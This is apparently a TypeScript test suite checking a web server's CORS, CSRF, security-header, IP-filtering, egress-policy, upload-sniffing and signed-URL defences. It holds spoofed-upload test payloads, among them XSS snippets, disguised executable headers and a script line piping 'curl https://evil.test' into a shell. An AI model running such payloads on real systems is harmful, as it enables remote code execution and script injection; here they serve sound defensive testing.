import { mkdtemp, rm } from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import { BlobAssetSchema, WorkspaceSchema, createUuidV7 } from '@yesson/contracts';
import { createBlobStore } from '@yesson/storage';
import type { FastifyInstance } from 'fastify';
import type { Kysely } from 'kysely';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { buildServer } from './app.js';
import { loadConfig } from './config.js';
import { createDatabase } from './db/client.js';
import { runMigrations } from './db/migrate.js';
import type { Database } from './db/types.js';
import { sendSignedWebhook } from './modules/automation/webhook.js';
import {
  buildSignedBlobUrl,
  sniffMagicBytes,
  verifyBlobUrlSignature,
} from './modules/media/blobs.js';
import { NotionApiClient } from './modules/portability/notion-client.js';
import {
  CSRF_COOKIE_NAME,
  CSRF_HEADER_NAME,
  type OutboundEgressPolicy,
  ipMatchesCidr,
  parseCidrRule,
  parseCookieHeader,
  parseTrustProxyEnv,
  signCsrfToken,
  verifyCsrfToken,
} from './modules/security/http-hardening.js';
import { discoverOidcConfiguration } from './modules/security/oidc.js';
import { WebhooksService } from './modules/webhooks/service.js';

const DATABASE_URL =
  process.env['DATABASE_URL'] ??
  'postgres://yesson:yesson_dev_password_change_me@localhost:5432/yesson_dev';

const TEST_AUTH_SECRET = 'yesson-pm14-01-hardening-test-secret-minimum-32-bytes';
const ALLOWED_ORIGIN = 'https://app.yesson.test';
const EVIL_ORIGIN = 'https://evil.attacker.test';
const USERCONTENT_ORIGIN = 'https://usercontent.yesson.test';

const VALID_TINY_PNG = Buffer.from(
  'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8/5+hHgAHggJ/PchI7wAAAABJRU5ErkJggg==',
  'base64',
);

function extractCookies(setCookie: string | string[] | undefined): {
  cookieHeader: string;
  cookieMap: Map<string, string>;
} {
  const list = Array.isArray(setCookie) ? setCookie : setCookie ? [setCookie] : [];
  const pairs = list.map((c) => c.split(';')[0] ?? '').filter(Boolean);
  const cookieHeader = pairs.join('; ');
  return { cookieHeader, cookieMap: parseCookieHeader(cookieHeader) };
}

describe('P-M14-01: HTTP/CORS/CSRF/Headers, IP-CIDR, Unified Egress, Magic-Byte & Usercontent Blobs', () => {
  let db: Kysely<Database>;
  let app: FastifyInstance;
  let tmpBlobDir: string;
  let ownerUserId: string;
  let workspaceId: string;
  let sessionCookieHeader: string;
  let csrfToken: string;

  const createdUserIds: string[] = [];
  const createdWorkspaceIds: string[] = [];

  beforeAll(async () => {
    await runMigrations(DATABASE_URL);
    db = createDatabase(DATABASE_URL);
    tmpBlobDir = await mkdtemp(path.join(os.tmpdir(), 'yesson-pm1401-blobs-'));
    const blobStore = createBlobStore({ driver: 'local-fs', rootDir: tmpBlobDir });

    app = await buildServer({
      config: {
        nodeEnv: 'test',
        version: '0.1.0-test',
        databaseUrl: DATABASE_URL,
        storageDriver: 'local-fs',
        blobStoreLocalDir: tmpBlobDir,
        authSecret: TEST_AUTH_SECRET,
        authBaseUrl: ALLOWED_ORIGIN,
        corsAllowedOrigins: [ALLOWED_ORIGIN],
        trustProxy: true,
        csrfRequireDoubleSubmit: true,
        requireAuth: true,
        usercontentOrigin: USERCONTENT_ORIGIN,
        blobSignedUrlTtlSeconds: 120,
        egressAllowedDomains: ['allowed.example.com', '*.trusted.example.org'],
        egressDeniedDomains: ['blocked.trusted.example.org'],
      },
      blobStore,
      unfurlOptions: {
        resolveDns: async () => [{ address: '93.184.216.34', family: 4 }],
        fetchImpl: async () =>
          new Response('<html><head><title>Allowed Page</title></head></html>', {
            status: 200,
            headers: { 'content-type': 'text/html' },
          }),
      },
    });

    // Sign up owner user and extract both session cookie and signed CSRF cookie
    const signUp = await app.inject({
      method: 'POST',
      url: '/api/auth/sign-up/email',
      headers: {
        origin: ALLOWED_ORIGIN,
        'sec-fetch-site': 'same-origin',
      },
      payload: {
        email: `pm14-owner-${createUuidV7().slice(-8)}@yesson.test`,
        password: 'StrongPassword123!',
        name: 'MS14 Owner',
      },
    });
    expect(signUp.statusCode).toBe(201);
    ownerUserId = (signUp.json() as { user: { id: string } }).user.id;
    createdUserIds.push(ownerUserId);

    const parsedCookies = extractCookies(signUp.headers['set-cookie']);
    sessionCookieHeader = parsedCookies.cookieHeader;
    csrfToken = parsedCookies.cookieMap.get(CSRF_COOKIE_NAME) ?? '';
    expect(csrfToken.length).toBeGreaterThan(20);

    // Create workspace with valid CSRF double-submit header
    const wsRes = await app.inject({
      method: 'POST',
      url: '/internal/workspaces',
      headers: {
        cookie: sessionCookieHeader,
        origin: ALLOWED_ORIGIN,
        'sec-fetch-site': 'same-origin',
        [CSRF_HEADER_NAME]: csrfToken,
      },
      payload: { slug: `pm14-ws-${createUuidV7().slice(-8)}`, name: 'MS14 Hardening WS' },
    });
    expect(wsRes.statusCode).toBe(201);
    workspaceId = WorkspaceSchema.parse(wsRes.json()).id;
    createdWorkspaceIds.push(workspaceId);
  });

  afterAll(async () => {
    for (const wsId of createdWorkspaceIds) {
      await db.deleteFrom('workspace').where('id', '=', wsId).execute();
    }
    for (const userId of createdUserIds) {
      await db.deleteFrom('user').where('id', '=', userId).execute();
    }
    await app.close();
    await db.destroy();
    await rm(tmpBlobDir, { recursive: true, force: true });
  });

  it('1. Enforces strict CORS_ALLOWED_ORIGINS allowlist and blocks cross-origin credential theft', async () => {
    // Wildcard '*' with credentials MUST fail closed on startup
    expect(() =>
      loadConfig({
        NODE_ENV: 'test',
        CORS_ALLOWED_ORIGINS: '*',
      }),
    ).toThrow(/Wildcard "\*" is forbidden/);

    // Disallowed origin gets NO Access-Control-Allow-Origin and NO Access-Control-Allow-Credentials
    const evilGet = await app.inject({
      method: 'GET',
      url: '/api/auth/session',
      headers: {
        origin: EVIL_ORIGIN,
        cookie: sessionCookieHeader,
      },
    });
    expect(evilGet.statusCode).toBe(200);
    expect(evilGet.headers['access-control-allow-origin']).toBeUndefined();
    expect(evilGet.headers['access-control-allow-credentials']).toBeUndefined();
    expect(String(evilGet.headers['vary'] ?? '').toLowerCase()).toContain('origin');

    // Disallowed origin OPTIONS preflight also receives no ACAO/ACAC
    const evilPreflight = await app.inject({
      method: 'OPTIONS',
      url: '/internal/workspaces',
      headers: {
        origin: EVIL_ORIGIN,
        'access-control-request-method': 'POST',
      },
    });
    expect(evilPreflight.headers['access-control-allow-origin']).toBeUndefined();
    expect(evilPreflight.headers['access-control-allow-credentials']).toBeUndefined();

    // Allowlisted origin gets exact ACAO + credentials: true
    const allowedGet = await app.inject({
      method: 'GET',
      url: '/api/auth/session',
      headers: {
        origin: ALLOWED_ORIGIN,
        cookie: sessionCookieHeader,
      },
    });
    expect(allowedGet.statusCode).toBe(200);
    expect(allowedGet.headers['access-control-allow-origin']).toBe(ALLOWED_ORIGIN);
    expect(allowedGet.headers['access-control-allow-credentials']).toBe('true');
  });

  it('2. Enforces Sec-Fetch-Site, Origin/Referer, and signed double-submit CSRF on cookie mutations', async () => {
    // Dedicated CSRF bootstrap endpoint mints/refreshes signed token
    const csrfRes = await app.inject({ method: 'GET', url: '/api/auth/csrf' });
    expect(csrfRes.statusCode).toBe(200);
    const csrfBody = csrfRes.json() as { csrf_token: string };
    expect(verifyCsrfToken(csrfBody.csrf_token, TEST_AUTH_SECRET)).toBe(true);

    // Expired CSRF token fails verification
    const pastToken = signCsrfToken(TEST_AUTH_SECRET, {
      ttlSeconds: 60,
      nowMs: Date.now() - 120_000,
    });
    expect(verifyCsrfToken(pastToken, TEST_AUTH_SECRET)).toBe(false);

    // 2a. Sec-Fetch-Site: cross-site rejected even if token were known
    const crossSiteRes = await app.inject({
      method: 'POST',
      url: '/internal/pages',
      headers: {
        cookie: sessionCookieHeader,
        origin: ALLOWED_ORIGIN,
        'sec-fetch-site': 'cross-site',
        [CSRF_HEADER_NAME]: csrfToken,
      },
      payload: { workspace_id: workspaceId, title: 'Cross-site CSRF' },
    });
    expect(crossSiteRes.statusCode).toBe(403);

    // 2b. Disallowed Origin rejected
    const badOriginRes = await app.inject({
      method: 'POST',
      url: '/internal/pages',
      headers: {
        cookie: sessionCookieHeader,
        origin: EVIL_ORIGIN,
        [CSRF_HEADER_NAME]: csrfToken,
      },
      payload: { workspace_id: workspaceId, title: 'Bad Origin CSRF' },
    });
    expect(badOriginRes.statusCode).toBe(403);

    // 2c. Origin: null (sandboxed iframe attack) rejected
    const nullOriginRes = await app.inject({
      method: 'POST',
      url: '/internal/pages',
      headers: {
        cookie: sessionCookieHeader,
        origin: 'null',
        [CSRF_HEADER_NAME]: csrfToken,
      },
      payload: { workspace_id: workspaceId, title: 'Null Origin CSRF' },
    });
    expect(nullOriginRes.statusCode).toBe(403);

    // 2d. Disallowed Referer (when Origin omitted) rejected
    const badRefererRes = await app.inject({
      method: 'POST',
      url: '/internal/pages',
      headers: {
        cookie: sessionCookieHeader,
        referer: `${EVIL_ORIGIN}/attack.html`,
        [CSRF_HEADER_NAME]: csrfToken,
      },
      payload: { workspace_id: workspaceId, title: 'Bad Referer CSRF' },
    });
    expect(badRefererRes.statusCode).toBe(403);

    // 2e. Missing X-CSRF-Token header on cookie-authenticated mutation rejected (403)
    const missingTokenRes = await app.inject({
      method: 'POST',
      url: '/internal/pages',
      headers: {
        cookie: sessionCookieHeader,
        origin: ALLOWED_ORIGIN,
        'sec-fetch-site': 'same-origin',
      },
      payload: { workspace_id: workspaceId, title: 'Missing Token CSRF' },
    });
    expect(missingTokenRes.statusCode).toBe(403);

    // 2f. Mismatched double-submit token rejected (403)
    const wrongTokenRes = await app.inject({
      method: 'POST',
      url: '/internal/pages',
      headers: {
        cookie: sessionCookieHeader,
        origin: ALLOWED_ORIGIN,
        'sec-fetch-site': 'same-origin',
        [CSRF_HEADER_NAME]: signCsrfToken(TEST_AUTH_SECRET),
      },
      payload: { workspace_id: workspaceId, title: 'Mismatched Token CSRF' },
    });
    expect(wrongTokenRes.statusCode).toBe(403);

    // 2g. Forged unsigned double-submit token matching both cookie & header rejected (403)
    const forgedToken = 'forged.9999999999.invalidsig';
    const sessionOnlyCookie = sessionCookieHeader
      .split(';')
      .map((s) => s.trim())
      .filter((s) => !s.startsWith(`${CSRF_COOKIE_NAME}=`))
      .join('; ');
    const forgedRes = await app.inject({
      method: 'POST',
      url: '/internal/pages',
      headers: {
        cookie: `${sessionOnlyCookie}; ${CSRF_COOKIE_NAME}=${forgedToken}`,
        origin: ALLOWED_ORIGIN,
        'sec-fetch-site': 'same-origin',
        [CSRF_HEADER_NAME]: forgedToken,
      },
      payload: { workspace_id: workspaceId, title: 'Forged Token CSRF' },
    });
    expect(forgedRes.statusCode).toBe(403);

    // 2h. Valid same-origin + allowlisted Origin + signed double-submit token SUCCEEDS (201)
    const validRes = await app.inject({
      method: 'POST',
      url: '/internal/pages',
      headers: {
        cookie: sessionCookieHeader,
        origin: ALLOWED_ORIGIN,
        'sec-fetch-site': 'same-origin',
        [CSRF_HEADER_NAME]: csrfToken,
      },
      payload: { workspace_id: workspaceId, title: 'Legitimate Authenticated Page' },
    });
    expect(validRes.statusCode).toBe(201);
  });

  it('3. Emits strict global security headers and HTTPS-only HSTS', async () => {
    const httpRes = await app.inject({
      method: 'GET',
      url: '/health',
    });
    expect(httpRes.statusCode).toBe(200);
    expect(httpRes.headers['x-content-type-options']).toBe('nosniff');
    expect(httpRes.headers['x-frame-options']).toBe('DENY');
    expect(httpRes.headers['referrer-policy']).toBe('strict-origin-when-cross-origin');
    expect(String(httpRes.headers['permissions-policy'] ?? '')).toContain('camera=()');
    expect(String(httpRes.headers['content-security-policy'] ?? '')).toContain(
      "frame-ancestors 'none'",
    );
    expect(httpRes.headers['strict-transport-security']).toBeUndefined();

    // HTTPS via trusted proxy emits Strict-Transport-Security
    const httpsRes = await app.inject({
      method: 'GET',
      url: '/health',
      headers: {
        'x-forwarded-proto': 'https',
      },
    });
    expect(httpsRes.statusCode).toBe(200);
    expect(httpsRes.headers['strict-transport-security']).toBe(
      'max-age=31536000; includeSubDomains',
    );
  });

  it('4. Enforces TRUST_PROXY and IPv4/IPv6 CIDR allowlist/denylist middleware', async () => {
    expect(parseTrustProxyEnv(undefined)).toBe(false);
    expect(parseTrustProxyEnv('true')).toBe(true);
    expect(parseTrustProxyEnv('2')).toBe(2);
    expect(parseTrustProxyEnv('127.0.0.1,10.0.0.0/8')).toEqual(['127.0.0.1', '10.0.0.0/8']);
    expect(ipMatchesCidr('::ffff:10.1.2.3', parseCidrRule('10.0.0.0/8'))).toBe(true);
    expect(ipMatchesCidr('2001:db8:abcd::42', parseCidrRule('2001:db8:abcd::/48'))).toBe(true);
    expect(ipMatchesCidr('2001:db8:ffff::42', parseCidrRule('2001:db8:abcd::/48'))).toBe(false);

    // 4a. With trustProxy: false, spoofed X-Forwarded-For is ignored
    const untrustedProxyApp = await buildServer({
      config: {
        nodeEnv: 'test',
        requireAuth: false,
        trustProxy: false,
        ipDenylist: ['203.0.113.0/24'],
      },
    });
    try {
      const res = await untrustedProxyApp.inject({
        method: 'GET',
        url: '/health',
        remoteAddress: '127.0.0.1',
        headers: { 'x-forwarded-for': '203.0.113.99' },
      });
      expect(res.statusCode).toBe(200);
    } finally {
      await untrustedProxyApp.close();
    }

    // 4b. With trustProxy: true, client IP from X-Forwarded-For is checked against denylist + allowlist
    const cidrApp = await buildServer({
      config: {
        nodeEnv: 'test',
        requireAuth: false,
        trustProxy: true,
        ipAllowlist: ['198.51.100.0/24', '2001:db8:abcd::/48'],
        ipDenylist: ['198.51.100.99/32'],
      },
    });
    try {
      const allowedV4 = await cidrApp.inject({
        method: 'GET',
        url: '/health',
        headers: { 'x-forwarded-for': '198.51.100.42' },
      });
      expect(allowedV4.statusCode).toBe(200);

      const allowedV6 = await cidrApp.inject({
        method: 'GET',
        url: '/health',
        headers: { 'x-forwarded-for': '2001:db8:abcd::1' },
      });
      expect(allowedV6.statusCode).toBe(200);

      // Denylist overrides allowlist
      const deniedSpecific = await cidrApp.inject({
        method: 'GET',
        url: '/health',
        headers: { 'x-forwarded-for': '198.51.100.99' },
      });
      expect(deniedSpecific.statusCode).toBe(403);

      // Outside allowlist is rejected
      const outsideAllow = await cidrApp.inject({
        method: 'GET',
        url: '/health',
        headers: { 'x-forwarded-for': '203.0.113.10' },
      });
      expect(outsideAllow.statusCode).toBe(403);
    } finally {
      await cidrApp.close();
    }
  });

  it('5. Enforces unified outbound SSRF/egress domain policy across unfurl, webhooks, automations, SSO discovery, and importers', async () => {
    const egressPolicy: OutboundEgressPolicy = {
      allowedDomains: ['allowed.example.com', '*.trusted.example.org'],
      deniedDomains: ['blocked.trusted.example.org'],
    };
    const publicDns = async () => [{ address: '93.184.216.34', family: 4 }];
    const okFetch = async () =>
      new Response(JSON.stringify({ ok: true }), {
        status: 200,
        headers: { 'content-type': 'application/json' },
      });

    // 5a. Unfurl (wired via server config egressAllowedDomains/egressDeniedDomains)
    const unfurlAllowed = await app.inject({
      method: 'POST',
      url: '/internal/unfurl',
      headers: {
        cookie: sessionCookieHeader,
        origin: ALLOWED_ORIGIN,
        'sec-fetch-site': 'same-origin',
        [CSRF_HEADER_NAME]: csrfToken,
      },
      payload: { url: 'https://allowed.example.com/article' },
    });
    expect(unfurlAllowed.statusCode).toBe(200);

    const unfurlDenied = await app.inject({
      method: 'POST',
      url: '/internal/unfurl',
      headers: {
        cookie: sessionCookieHeader,
        origin: ALLOWED_ORIGIN,
        'sec-fetch-site': 'same-origin',
        [CSRF_HEADER_NAME]: csrfToken,
      },
      payload: { url: 'https://blocked.trusted.example.org/secret' },
    });
    expect(unfurlDenied.statusCode).toBe(400);

    const unfurlUnlisted = await app.inject({
      method: 'POST',
      url: '/internal/unfurl',
      headers: {
        cookie: sessionCookieHeader,
        origin: ALLOWED_ORIGIN,
        'sec-fetch-site': 'same-origin',
        [CSRF_HEADER_NAME]: csrfToken,
      },
      payload: { url: 'https://other-domain.example.net/page' },
    });
    expect(unfurlUnlisted.statusCode).toBe(400);

    // 5b. Outbound Webhooks service blocks denied & unlisted domains
    const webhooksService = new WebhooksService(db, TEST_AUTH_SECRET, {
      resolveDns: publicDns,
      egressPolicy,
    });
    await expect(
      (
        webhooksService as unknown as { validateTargetUrl: (u: string) => Promise<string> }
      ).validateTargetUrl('https://blocked.trusted.example.org/hook'),
    ).rejects.toThrow(/egress denylist/);
    await expect(
      (
        webhooksService as unknown as { validateTargetUrl: (u: string) => Promise<string> }
      ).validateTargetUrl('https://unlisted.example.net/hook'),
    ).rejects.toThrow(/egress allowlist/);
    await expect(
      (
        webhooksService as unknown as { validateTargetUrl: (u: string) => Promise<string> }
      ).validateTargetUrl('https://sub.trusted.example.org/hook'),
    ).resolves.toBe('https://sub.trusted.example.org/hook');

    // 5c. Automation Webhooks (`sendSignedWebhook`) enforces same policy
    await expect(
      sendSignedWebhook(
        {
          url: 'https://blocked.trusted.example.org/auto',
          payload: { test: true },
          runId: createUuidV7(),
        },
        { resolveDns: publicDns, fetchImpl: okFetch, egressPolicy },
      ),
    ).rejects.toThrow(/egress denylist/);
    const autoOk = await sendSignedWebhook(
      {
        url: 'https://sub.trusted.example.org/auto',
        payload: { test: true },
        runId: createUuidV7(),
      },
      { resolveDns: publicDns, fetchImpl: okFetch, egressPolicy },
    );
    expect(autoOk.ok).toBe(true);

    // 5d. SSO OIDC Discovery enforces same policy
    await expect(
      discoverOidcConfiguration('https://blocked.trusted.example.org', {
        resolveDns: publicDns,
        egressPolicy,
        fetchFn: okFetch,
      }),
    ).rejects.toThrow(/egress denylist/);
    await expect(
      discoverOidcConfiguration('https://unlisted-idp.example.net', {
        resolveDns: publicDns,
        egressPolicy,
        fetchFn: okFetch,
      }),
    ).rejects.toThrow(/egress allowlist/);

    // 5e. Notion Importer (`NotionApiClient`) enforces same policy on API calls & file downloads
    const blockedNotion = new NotionApiClient({
      token: 'secret_test',
      baseUrl: 'https://blocked.trusted.example.org',
      resolveDns: publicDns,
      egressPolicy,
      fetchFn: okFetch,
    });
    await expect(blockedNotion.search()).rejects.toThrow(/egress denylist/);

    const allowedNotion = new NotionApiClient({
      token: 'secret_test',
      baseUrl: 'https://allowed.example.com',
      resolveDns: publicDns,
      egressPolicy,
      fetchFn: async () =>
        new Response(VALID_TINY_PNG, {
          status: 200,
          headers: { 'content-type': 'image/png' },
        }),
    });
    await expect(
      allowedNotion.downloadFile('https://unlisted.example.net/file.png'),
    ).rejects.toThrow(/egress allowlist/);
    const dlOk = await allowedNotion.downloadFile('https://files.trusted.example.org/img.png');
    expect(dlOk.buffer.equals(VALID_TINY_PNG)).toBe(true);
  });

  it('6. Sniffs magic bytes on streaming uploads to reject disguised HTML/SVG/executables and isolate active content', async () => {
    // Unit sniff checks
    expect(sniffMagicBytes(VALID_TINY_PNG)?.mimeType).toBe('image/png');
    expect(sniffMagicBytes(Buffer.from('<!doctype html><script>alert(1)</script>'))?.mimeType).toBe(
      'text/html',
    );
    expect(
      sniffMagicBytes(Buffer.from('<svg xmlns="http://www.w3.org/2000/svg"/>'))?.mimeType,
    ).toBe('image/svg+xml');
    expect(sniffMagicBytes(Buffer.from([0x4d, 0x5a, 0x90, 0x00]))?.mimeType).toBe(
      'application/vnd.microsoft.portable-executable',
    );
    expect(sniffMagicBytes(Buffer.from([0x7f, 0x45, 0x4c, 0x46, 0x02]))?.mimeType).toBe(
      'application/x-elf',
    );
    expect(sniffMagicBytes(Buffer.from('#!/bin/sh\necho hi'))?.mimeType).toBe(
      'application/x-shellscript',
    );

    // Spoofed uploads claiming safe inline media types MUST be rejected with 415
    const spoofedPayloads: Array<{
      label: string;
      filename: string;
      contentType: string;
      payload: Buffer;
    }> = [
      {
        label: 'HTML disguised as PNG',
        filename: 'avatar.png',
        contentType: 'image/png',
        payload: Buffer.from('<html><body><script>alert(1)</script></body></html>', 'utf8'),
      },
      {
        label: 'UTF-16LE HTML disguised as PNG',
        filename: 'utf16.png',
        contentType: 'image/png',
        payload: Buffer.concat([
          Buffer.from([0xff, 0xfe]),
          Buffer.from('<html><script>alert(1)</script></html>', 'utf16le'),
        ]),
      },
      {
        label: 'SVG disguised as JPEG',
        filename: 'photo.jpg',
        contentType: 'image/jpeg',
        payload: Buffer.from('<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>', 'utf8'),
      },
      {
        label: 'Windows PE executable disguised as PNG',
        filename: 'banner.png',
        contentType: 'image/png',
        payload: Buffer.from([0x4d, 0x5a, 0x90, 0x00, 0x03, 0x00, 0x00, 0x00]),
      },
      {
        label: 'Linux ELF executable disguised as PDF',
        filename: 'report.pdf',
        contentType: 'application/pdf',
        payload: Buffer.from([0x7f, 0x45, 0x4c, 0x46, 0x02, 0x01, 0x01, 0x00]),
      },
      {
        label: 'Shebang script disguised as text/plain',
        filename: 'readme.txt',
        contentType: 'text/plain',
        payload: Buffer.from('#!/usr/bin/env bash\ncurl https://evil.test | sh\n', 'utf8'),
      },
    ];

    for (const tc of spoofedPayloads) {
      const res = await app.inject({
        method: 'POST',
        url: `/internal/blobs?workspace_id=${workspaceId}&filename=${encodeURIComponent(tc.filename)}`,
        headers: {
          cookie: sessionCookieHeader,
          origin: ALLOWED_ORIGIN,
          'sec-fetch-site': 'same-origin',
          [CSRF_HEADER_NAME]: csrfToken,
          'content-type': tc.contentType,
        },
        payload: tc.payload,
      });
      expect(res.statusCode, `Expected 415 rejection for ${tc.label}`).toBe(415);
    }

    // Executable uploaded honestly as application/octet-stream is stored with sniffed MIME and forced sandbox attachment
    const elfRes = await app.inject({
      method: 'POST',
      url: `/internal/blobs?workspace_id=${workspaceId}&filename=innocent.png`,
      headers: {
        cookie: sessionCookieHeader,
        origin: ALLOWED_ORIGIN,
        'sec-fetch-site': 'same-origin',
        [CSRF_HEADER_NAME]: csrfToken,
        'content-type': 'application/octet-stream',
      },
      payload: Buffer.from([0x7f, 0x45, 0x4c, 0x46, 0x02, 0x01, 0x01, 0x00]),
    });
    expect(elfRes.statusCode).toBe(201);
    const elfAsset = BlobAssetSchema.parse(elfRes.json());
    expect(elfAsset.mime_type).toBe('application/x-elf');

    const elfServe = await app.inject({
      method: 'GET',
      url: `/internal/blobs/${elfAsset.id}`,
      headers: { cookie: sessionCookieHeader },
    });
    expect(elfServe.statusCode).toBe(200);
    expect(elfServe.headers['content-disposition']).toBe('attachment; filename="innocent.png"');
    expect(elfServe.headers['content-security-policy']).toBe("default-src 'none'; sandbox");
    expect(elfServe.headers['x-content-type-options']).toBe('nosniff');
  });

  it('7. Emits USERCONTENT_ORIGIN short-lived HMAC-signed blob URLs (?exp=&sig=) and rejects tampered/expired URLs', async () => {
    const uploadRes = await app.inject({
      method: 'POST',
      url: `/internal/blobs?workspace_id=${workspaceId}&filename=valid.png`,
      headers: {
        cookie: sessionCookieHeader,
        origin: ALLOWED_ORIGIN,
        'sec-fetch-site': 'same-origin',
        [CSRF_HEADER_NAME]: csrfToken,
        'content-type': 'image/png',
      },
      payload: VALID_TINY_PNG,
    });
    expect(uploadRes.statusCode).toBe(201);
    const asset = BlobAssetSchema.parse(uploadRes.json());

    // URL targets USERCONTENT_ORIGIN with ?exp=...&sig=...
    expect(asset.url.startsWith(`${USERCONTENT_ORIGIN}/internal/blobs/${asset.id}?`)).toBe(true);
    const parsedUrl = new URL(asset.url);
    const exp = parsedUrl.searchParams.get('exp');
    const sig = parsedUrl.searchParams.get('sig');
    expect(exp).toBeTruthy();
    expect(sig).toBeTruthy();

    const ttlRemaining = Number(exp) - Math.floor(Date.now() / 1000);
    expect(ttlRemaining).toBeGreaterThan(60);
    expect(ttlRemaining).toBeLessThanOrEqual(125);

    // Valid signed URL works WITHOUT session cookies (isolated usercontent origin flow)
    const signedFetch = await app.inject({
      method: 'GET',
      url: `${parsedUrl.pathname}${parsedUrl.search}`,
    });
    expect(signedFetch.statusCode).toBe(200);
    expect(signedFetch.rawPayload.equals(VALID_TINY_PNG)).toBe(true);
    expect(signedFetch.headers['referrer-policy']).toBe('no-referrer');
    expect(signedFetch.headers['cross-origin-resource-policy']).toBe('cross-origin');
    expect(signedFetch.headers['content-disposition']).toBe('inline; filename="valid.png"');

    // Unsigned unauthenticated request is rejected (401)
    const unsignedFetch = await app.inject({
      method: 'GET',
      url: `/internal/blobs/${asset.id}`,
    });
    expect(unsignedFetch.statusCode).toBe(401);

    // Tampered signature rejected (403)
    const tamperedSig = await app.inject({
      method: 'GET',
      url: `/internal/blobs/${asset.id}?exp=${exp}&sig=${sig}tampered`,
    });
    expect(tamperedSig.statusCode).toBe(403);

    // Tampered expiration rejected (403)
    const tamperedExp = await app.inject({
      method: 'GET',
      url: `/internal/blobs/${asset.id}?exp=${Number(exp) + 9999}&sig=${sig}`,
    });
    expect(tamperedExp.statusCode).toBe(403);

    // Expired signed URL rejected (403)
    const expiredUrl = new URL(
      buildSignedBlobUrl(
        {
          blobId: asset.id,
          workspaceId,
          usercontentOrigin: USERCONTENT_ORIGIN,
          expiresInSeconds: 30,
          nowMs: Date.now() - 120_000,
        },
        TEST_AUTH_SECRET,
      ),
    );
    expect(
      verifyBlobUrlSignature(
        {
          blobId: asset.id,
          workspaceId,
          exp: expiredUrl.searchParams.get('exp') ?? '',
          sig: expiredUrl.searchParams.get('sig') ?? '',
        },
        TEST_AUTH_SECRET,
      ),
    ).toBe(false);
    const expiredFetch = await app.inject({
      method: 'GET',
      url: `${expiredUrl.pathname}${expiredUrl.search}`,
    });
    expect(expiredFetch.statusCode).toBe(403);
  });
});
